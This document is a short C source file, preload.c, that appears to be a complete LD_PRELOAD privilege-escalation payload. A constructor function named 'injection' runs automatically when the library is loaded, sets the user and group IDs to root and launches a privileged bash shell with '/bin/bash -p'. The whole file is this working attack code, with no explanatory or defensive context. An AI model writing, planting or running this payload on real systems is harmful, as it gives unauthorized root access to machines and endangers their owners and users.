//preload.c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

void __attribute__((constructor)) injection()
{
    setuid(0);
    setgid(0);
    system("/bin/bash -p");
}
